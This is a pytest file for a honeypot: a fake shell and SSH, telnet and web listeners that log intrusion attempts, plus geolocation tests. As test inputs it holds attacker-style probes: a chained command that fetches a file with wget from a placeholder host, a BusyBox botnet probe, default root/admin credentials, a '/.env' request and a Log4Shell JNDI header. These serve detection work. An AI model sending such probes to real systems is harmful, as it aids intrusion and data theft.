"""The fake shell and the three doors, started in this process on free ports."""

import json
import socket
import threading
import time
import urllib.error
import urllib.request

import paramiko
import pytest

from honeypot import events, shell, ssh, telnet, web
from detect.geo import ChainLocator, DbipLocator, SimulationLocator


def test_shell_answers_and_never_runs_anything(tmp_path):
    s = shell.Session("root")
    out, closed = shell.respond(f"touch {tmp_path}/made; wget http://203.0.113.5/x; whoami", s)
    assert "failed: Connection timed out" in out and out.endswith("root\n") and not closed
    assert not (tmp_path / "made").exists()
    assert shell.respond("exit", s) == ("", True)
    assert "applet not found" in shell.respond("/bin/busybox HCHILE", s)[0]


def _free_port():
    with socket.socket() as sock:
        sock.bind(("127.0.0.1", 0))
        return sock.getsockname()[1]


@pytest.fixture(scope="module")
def doors(tmp_path_factory):
    log = tmp_path_factory.mktemp("log") / "events.jsonl"
    events.open_log(str(log))
    events.ready = True
    ports = {"ssh": _free_port(), "telnet": _free_port(), "http": _free_port()}
    key = paramiko.RSAKey.generate(2048)
    for target, args in ((ssh.serve, (ports["ssh"], key, "127.0.0.1")), (telnet.serve, (ports["telnet"], "127.0.0.1")),
                         (web.serve, (ports["http"], "127.0.0.1"))):
        threading.Thread(target=target, args=args, daemon=True).start()
    time.sleep(0.5)
    return ports, log


def _logged(log):
    time.sleep(0.3)
    return [json.loads(line) for line in log.read_text().splitlines()]


def test_ssh_refuses_then_accepts_a_default_pair_and_logs_commands(doors):
    ports, log = doors
    transport = paramiko.Transport(socket.create_connection(("127.0.0.1", ports["ssh"])))
    transport.start_client()
    assert transport.remote_version == ssh.BANNER
    with pytest.raises(paramiko.AuthenticationException):
        transport.auth_password("root", "wrong")
    transport.auth_password("root", "admin")
    chan = transport.open_session()
    chan.exec_command("uname -a")
    assert b"GNU/Linux" in chan.recv(4096)
    transport.close()
    seen = [(e["event"], e.get("username"), e.get("command")) for e in _logged(log) if e["proto"] == "ssh"]
    assert ("login_failed", "root", None) in seen and ("login_success", "root", None) in seen
    assert ("command", "root", "uname -a") in seen


def test_telnet_login_and_shell(doors):
    ports, log = doors
    sock = socket.create_connection(("127.0.0.1", ports["telnet"]), timeout=3)
    time.sleep(0.1)
    sock.recv(100)
    sock.sendall(b"admin\r\n")
    time.sleep(0.1)
    sock.recv(100)
    sock.sendall(b"admin\r\n")
    time.sleep(0.2)
    assert b"BusyBox" in sock.recv(200)
    sock.sendall(b"/bin/busybox HCHILE\r\nexit\r\n")
    time.sleep(0.3)
    sock.close()
    got = [e for e in _logged(log) if e["proto"] == "telnet"]
    assert any(e["event"] == "login_success" and e["username"] == "admin" for e in got)
    assert any(e.get("command") == "/bin/busybox HCHILE" for e in got)


def test_web_logs_path_agent_and_posted_login(doors):
    ports, log = doors
    base = f"http://127.0.0.1:{ports['http']}"
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    assert opener.open(base + "/").status == 200
    with pytest.raises(urllib.error.HTTPError):
        opener.open(urllib.request.Request(base + "/.env", headers={"User-Agent": "${jndi:ldap://x}"}))
    with pytest.raises(urllib.error.HTTPError):
        opener.open(base + "/login", data=b"username=admin&password=hunter2")
    got = [e for e in _logged(log) if e["proto"] == "http"]
    assert any(e["path"] == "/.env" and e["status"] == 404 and e["user_agent"].startswith("${jndi") for e in got)
    assert any(e["path"] == "/login" and e.get("password") == "hunter2" and e["status"] == 401 for e in got)


def test_locators(tmp_path):
    csv = tmp_path / "dbip.csv"
    csv.write_text("203.0.113.0,203.0.113.255,SA,CL,Tarapaca,Iquique,-20.21,-70.15\n198.51.100.0,198.51.100.127,EU,DE,Hesse,Frankfurt,50.11,8.68\n")
    dbip = DbipLocator(csv)
    assert dbip.locate("203.0.113.9")["label"] == "Iquique, CL"
    assert dbip.locate("198.51.100.200") is None and dbip.locate("10.0.0.1") is None
    sim = SimulationLocator("attacks/scenarios.yaml")
    assert sim.locate("172.30.0.23")["simulated"] is True
    assert ChainLocator(sim, dbip).locate("198.51.100.5")["simulated"] is False
